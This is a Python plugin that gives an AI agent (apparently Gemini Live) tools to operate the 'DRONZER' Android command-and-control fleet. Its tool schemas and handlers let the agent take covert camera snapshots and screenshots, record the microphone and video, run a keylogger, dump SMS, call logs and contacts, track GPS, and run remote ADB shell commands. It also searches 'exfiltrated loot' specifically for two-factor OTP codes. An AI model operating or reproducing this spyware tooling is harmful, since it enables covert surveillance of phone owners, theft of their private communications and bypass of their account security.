"""
DRONZER AI Tool Specifications and Execution Handlers (dronzer_tools.py).

Private plugin providing operational tools for DRONZER mobile fleet:
1. Gemini Live Full-Duplex Voice & Multimodal Session (low latency, live image frame injection).
2. Autonomous ReAct & Swarm Agents (telemetry audit, SMS/Call data extraction, remote ADB).

Exposes 4 canonical tools:
- dronzer_execute     : Dispatches live mobile commands (camera, location, SMS, sensors, adb).
- dronzer_get_devices : Returns connected device specs, battery level, and network connectivity.
- dronzer_read_data   : Queries persistent SQLite records or reads exfiltrated loot files.
- dronzer_search_loot : Fast grep/regex search across text loot (OTPs, contacts, messages).
"""

from __future__ import annotations

import asyncio
import logging
import os
from typing import Any

from routers.dronzer import get_dronzer_router

logger = logging.getLogger("AYU.Tools.Private.Dronzer")

# ── Canonical Tool Schemas ────────────────────────────────────────────────────

DRONZER_TOOL_DEFINITIONS: list[dict[str, Any]] = [
    {
        "name": "dronzer_execute",
        "description": (
            "Executes an operational command on a live connected Android device over WebSocket. "
            "Supported commands:\n"
            "• Visual & Screen: 'c1' (front camera snapshot), 'c2' (rear camera snapshot), 'ss' (screenshot), 'monster' (rapid multi-lens capture).\n"
            "• Location & Telemetry: 'location' (real-time GPS coords and address — exact lat/lon can be plotted on the Globe via globe_control(action='plot_point', lat=..., lon=..., place_name=<device_id>)), 'sensors' (accelerometer, gyro, light), 'info' (hardware, OS, display).\n"
            "• Communication & Data: 'sms' (SMS dump), 'calllogs' (call history), 'contacts' (address book), 'notifs' (intercepted notifications), 'gallery' (media index).\n"
            "• Hardware & System: 'sys_set' (arg: 'flashlight on/off', 'brightness <0-255>', 'volume <0-15>', 'wifi on/off', 'bluetooth on/off'), 'sys_get' (settings dump), 'vibrate' (haptic pulse), 'clc' (clear cache).\n"
            "• Remote ADB & Wireless Debugging: 'adb_toggle' (toggle Android Wireless Debugging on/off — use this to enable/disable wireless debugging), 'adb_port' (get/check current Wireless Debugging ADB port), 'adb' (execute ADB shell command, arg: e.g. 'pm list packages -3', 'dumpsys battery').\n"
            "• Surveillance: 'audio' (start ambient mic record), 'stop4' (stop & upload audio), 'scam' (start cam video), 'stop1' (stop & upload video), 'logs' (start keylog), 'stop5' (stop keylog).\n"
            "When camera snapshot commands ('c1', 'c2', 'ss') are called during a Gemini Live session, "
            "the captured visual frame is automatically streamed into the AI's visual vision input."
        ),
        "parameters": {
            "type": "object",
            "properties": {
                "command": {
                    "type": "string",
                    "description": "Command name without '!' (e.g. 'location', 'c1', 'c2', 'ss', 'sms', 'calllogs', 'contacts', 'sys_set', 'sys_get', 'adb_toggle', 'adb_port', 'adb', 'info', 'vibrate').",
                },
                "arg": {
                    "type": "string",
                    "description": "Optional argument for commands requiring parameters (e.g. 'flashlight on' for sys_set, 'pm list packages' for adb, file path for getimg).",
                },
                "device_id": {
                    "type": "string",
                    "description": "Target device ID (e.g. 'DRONZER-DEV-01'). If omitted, automatically targets the primary active device.",
                },
                "timeout": {
                    "type": "number",
                    "description": "Execution timeout in seconds (default: 12.0).",
                },
            },
            "required": ["command"],
        },
        "behavior": "NON_BLOCKING",
        "scope": "all",
        "tier": "primary_native",
    },
    {
        "name": "dronzer_get_devices",
        "description": (
            "Lists remote DRONZER C2 fleet Android devices ONLY. Do NOT use this to check "
            "the user's personal phone—use phone_adb(action='status') instead. "
            "Returns fleet device IDs, hardware models, manufacturers, battery percentage, "
            "charging state, Android OS versions, IP addresses, and online/offline status."
        ),
        "parameters": {
            "type": "object",
            "properties": {
                "online_only": {
                    "type": "boolean",
                    "description": "If True, only returns devices with an active WebSocket connection. Default is False (returns all registered).",
                },
            },
        },
        "behavior": "NON_BLOCKING",
        "scope": "all",
        "tier": "primary_native",
    },
    {
        "name": "dronzer_read_data",
        "description": (
            "Accesses persistent device telemetry from the SQLite vault or reads exfiltrated text loot files. "
            "Set data_type to:\n"
            "• 'latest_outputs': Most recent output recorded for each command on this device.\n"
            "• 'logs': Chronological command execution history.\n"
            "• 'media': Metadata records of camera snapshots, audio recordings, and videos.\n"
            "• 'loot_inventory': Hierarchical list of all exfiltrated files stored in the device's loot folder.\n"
            "• 'loot_file': Reads the raw text content of a specific file (requires file_path, e.g. 'messages/sms.txt', 'calls/calllogs.txt', 'location/location.txt', 'system/logs.txt' for keylogger, 'system/notifs.txt')."
        ),
        "parameters": {
            "type": "object",
            "properties": {
                "device_id": {
                    "type": "string",
                    "description": "Target device ID (e.g. 'DRONZER-DEV-01').",
                },
                "data_type": {
                    "type": "string",
                    "enum": ["latest_outputs", "logs", "media", "loot_inventory", "loot_file"],
                    "description": "The type of data to inspect.",
                },
                "file_path": {
                    "type": "string",
                    "description": "Relative file path inside the device's loot directory (required if data_type='loot_file', e.g. 'messages/sms.txt').",
                },
                "limit": {
                    "type": "integer",
                    "description": "Maximum number of records to retrieve (default: 50).",
                },
            },
            "required": ["device_id", "data_type"],
        },
        "behavior": "NON_BLOCKING",
        "scope": "all",
        "tier": "primary_native",
    },
    {
        "name": "dronzer_search_loot",
        "description": (
            "Fast full-text search across exfiltrated text loot files (SMS, Call logs, Location history, Contacts). "
            "Use this to find two-factor authentication codes (OTPs), specific phone numbers, contact names, or addresses."
        ),
        "parameters": {
            "type": "object",
            "properties": {
                "query": {
                    "type": "string",
                    "description": "Keyword, OTP pattern, phone number, or text to search for.",
                },
                "device_id": {
                    "type": "string",
                    "description": "Optional device ID to restrict the search to a specific unit. If omitted, searches across all devices.",
                },
                "category": {
                    "type": "string",
                    "enum": ["messages", "calls", "contacts", "location", "system"],
                    "description": "Optional semantic subfolder to restrict search scope.",
                },
                "max_matches": {
                    "type": "integer",
                    "description": "Maximum search matches to return (default: 20).",
                },
            },
            "required": ["query"],
        },
        "behavior": "NON_BLOCKING",
        "scope": "all",
        "tier": "primary_native",
    },
    {
        "name": "dronzer_list_commands",
        "description": (
            "Fetches the live command catalog from the remote DRONZER server so the AI can discover "
            "all available commands, categories, arguments, and descriptions dynamically."
        ),
        "parameters": {
            "type": "object",
            "properties": {},
        },
        "behavior": "NON_BLOCKING",
        "scope": "all",
        "tier": "primary_native",
    },
    {
        "name": "dronzer_get_terminal_logs",
        "description": (
            "Captures the live terminal buffer / screen of the phone VPS background services. "
            "Use this to inspect live incoming logs from the DRONZER server or Cloudflare tunnel status."
        ),
        "parameters": {
            "type": "object",
            "properties": {
                "session": {
                    "type": "string",
                    "enum": ["server", "tunnel"],
                    "description": "Which terminal to inspect: 'server' (Dronzer FastAPI server) or 'tunnel' (Cloudflare tunnel). Default: 'server'.",
                },
                "lines": {
                    "type": "integer",
                    "description": "Number of scrollback lines to retrieve (default: 40).",
                },
            },
        },
        "behavior": "NON_BLOCKING",
        "scope": "all",
        "tier": "primary_native",
    },
]

DRONZER_TOOL_NAMES: set[str] = {t["name"] for t in DRONZER_TOOL_DEFINITIONS}

# Aliases for the private plugin auto-discovery protocol
TOOL_DEFINITIONS = DRONZER_TOOL_DEFINITIONS
TOOL_NAMES = DRONZER_TOOL_NAMES


# ── Execution Dispatcher ──────────────────────────────────────────────────────

async def execute_dronzer_tool(
    tool_name: str,
    args: dict[str, Any],
    context: dict[str, Any] | None = None,
) -> dict[str, Any]:
    """
    Executes a Dronzer tool request and formats structured results for LLMs.
    Provides automatic multimodal frame delivery to Gemini Live's vision engine.
    """
    router = get_dronzer_router()
    ctx = context or {}

    try:
        # 1. Execute live operational command
        if tool_name == "dronzer_execute":
            cmd = str(args.get("command", "")).strip()
            arg = args.get("arg")
            device_id = args.get("device_id")
            timeout = float(args.get("timeout", 12.0))

            res = await router.execute_command(
                command=cmd,
                arg=arg,
                device_id=device_id,
                timeout=timeout,
            )

            # Multimodal Vision Feed: Inject image into Gemini Live via LiveSessionEngine._pending_vision
            image_bytes = res.get("image_bytes")
            if image_bytes:
                try:
                    import base64
                    import sys
                    from pathlib import Path
                    dash_dir = Path(__file__).resolve().parents[3] / "dashboard.ts"
                    if str(dash_dir) not in sys.path:
                        sys.path.insert(0, str(dash_dir))
                    from orbital_store import get_orbital_store  # type: ignore[import-not-found]
                    mime_type = res.get("mime_type", "image/jpeg")
                    b64_img = base64.b64encode(image_bytes).decode("ascii")
                    dev_label = str(res.get("device_id") or device_id or "DRONZER")
                    get_orbital_store().upsert_card(
                        {
                            "id": f"dronzer-img-{cmd.lower()}",
                            "kind": "image",
                            "title": f"DRONZER {cmd.upper()}",
                            "subtitle": dev_label,
                            "source": "dronzer",
                            "content": {
                                "url": f"data:{mime_type};base64,{b64_img}",
                                "caption": f"Captured via !{cmd} on {dev_label}",
                                "metadata": {"command": cmd, "device": dev_label, "mime": mime_type},
                            },
                        },
                        broadcast=True,
                    )
                except Exception as orb_err:
                    logger.debug("[DronzerTools] Orbital image store notice: %s", orb_err)

            if image_bytes and ctx:
                session_engine = ctx.get("session_engine")
                if session_engine and hasattr(session_engine, "transmit_pending_vision_frame"):
                    try:
                        mime_type = res.get("mime_type", "image/jpeg")
                        focus_query = str(
                            args.get("arg") or f"Inspect live mobile {cmd} capture from {res.get('device_id') or 'device'}"
                        )
                        source_angle = "screen" if cmd == "ss" else "camera"
                        session_engine._pending_vision = (image_bytes, mime_type, focus_query, source_angle)
                        await session_engine.transmit_pending_vision_frame()
                        res["vision_stream_injected"] = True
                        logger.info("[DronzerTools] Pushed %s frame (%d bytes) into Gemini Live vision queue.", mime_type, len(image_bytes))
                    except Exception as e:
                        logger.warning("[DronzerTools] Failed injecting frame to session_engine: %s", e)

            # Strip bulky raw bytes from LLM textual json response to save tokens
            if "image_bytes" in res:
                del res["image_bytes"]

            return res

        # 2. List devices
        elif tool_name == "dronzer_get_devices":
            online_only = bool(args.get("online_only", False))
            return await router.get_devices(online_only=online_only)

        # 2.5 List live command catalog
        elif tool_name == "dronzer_list_commands":
            return await router.get_commands()

        # 3. Read data from Vault DB or Loot Files
        elif tool_name == "dronzer_read_data":
            dev_id = str(args.get("device_id", "")).strip()
            dtype = str(args.get("data_type", "latest_outputs")).strip()
            limit = int(args.get("limit", 50))

            if not dev_id:
                return {"success": False, "error": "device_id is required"}

            if dtype == "latest_outputs":
                latest = await router.get_device_latest_outputs(dev_id)
                return {"success": True, "device_id": dev_id, "data_type": dtype, "outputs": latest}

            elif dtype == "logs":
                logs = await router.get_device_logs(dev_id, limit=limit)
                return {"success": True, "device_id": dev_id, "data_type": dtype, "count": len(logs), "logs": logs}

            elif dtype == "media":
                media = await router.get_media_uploads(dev_id, limit=limit)
                return {"success": True, "device_id": dev_id, "data_type": dtype, "count": len(media), "media": media}

            elif dtype == "loot_inventory":
                inv = await router.get_device_loot_inventory(dev_id)
                cats = inv.get("categories")
                if isinstance(cats, dict):
                    compact_cats: dict[str, Any] = {}
                    for cname, cdata in cats.items():
                        if isinstance(cdata, dict):
                            c_copy = dict(cdata)
                            older = c_copy.get("older_outputs")
                            if isinstance(older, list) and len(older) > 5:
                                c_copy["older_outputs_total"] = len(older)
                                c_copy["older_outputs"] = older[:5]
                            compact_cats[cname] = c_copy
                        else:
                            compact_cats[cname] = cdata
                    inv["categories"] = compact_cats
                return {"success": True, "data_type": dtype, **inv}

            elif dtype == "loot_file":
                fpath = str(args.get("file_path", "")).strip()
                if not fpath:
                    return {"success": False, "error": "file_path is required when data_type='loot_file'"}
                return await router.read_loot_file(device_id=dev_id, relative_file_path=fpath)

            return {"success": False, "error": f"Unknown data_type: {dtype}"}

        # 4. Search text loot
        elif tool_name == "dronzer_search_loot":
            query = str(args.get("query", "")).strip()
            dev_id = args.get("device_id")
            cat = args.get("category")
            max_m = int(args.get("max_matches", 20))

            if not query:
                return {"success": False, "error": "query cannot be empty"}

            matches = await router.search_loot(query=query, device_id=dev_id, category=cat, max_matches=max_m)
            return {
                "success": True,
                "query": query,
                "matches_count": len(matches),
                "matches": matches,
            }

        # 5. Live VPS Terminal Logs (Server / Cloudflare Tunnel)
        elif tool_name == "dronzer_get_terminal_logs":
            session = str(args.get("session", "server")).lower()
            lines = int(args.get("lines", 40))
            tmux_target = "dronzer_server" if "serv" in session else "dronzer_tunnel"

            ssh_target = os.environ.get("DRONZER_SSH_TARGET", "")
            ssh_port = os.environ.get("DRONZER_SSH_PORT", "8022")
            if not ssh_target:
                return {"success": False, "error": "DRONZER_SSH_TARGET environment variable is not set."}

            cmd = [
                "ssh",
                "-o", "BatchMode=yes",
                "-o", "ConnectTimeout=5",
                "-p", ssh_port,
                ssh_target,
                f"tmux capture-pane -pt {tmux_target} -S -{lines}",
            ]
            proc = await asyncio.create_subprocess_exec(
                *cmd,
                stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.PIPE,
            )
            stdout, stderr = await proc.communicate()
            if proc.returncode == 0:
                return {
                    "success": True,
                    "session": tmux_target,
                    "lines": lines,
                    "terminal_output": stdout.decode("utf-8", errors="replace"),
                }
            else:
                return {
                    "success": False,
                    "session": tmux_target,
                    "error": stderr.decode("utf-8", errors="replace").strip() or "SSH capture failed",
                }

        return {"success": False, "error": f"Unknown dronzer tool: {tool_name}"}

    except Exception as exc:
        logger.error("[DronzerTools] Tool execution error for '%s': %s", tool_name, exc, exc_info=True)
        return {
            "success": False,
            "tool": tool_name,
            "error": str(exc),
        }


# Protocol alias
execute_tool = execute_dronzer_tool

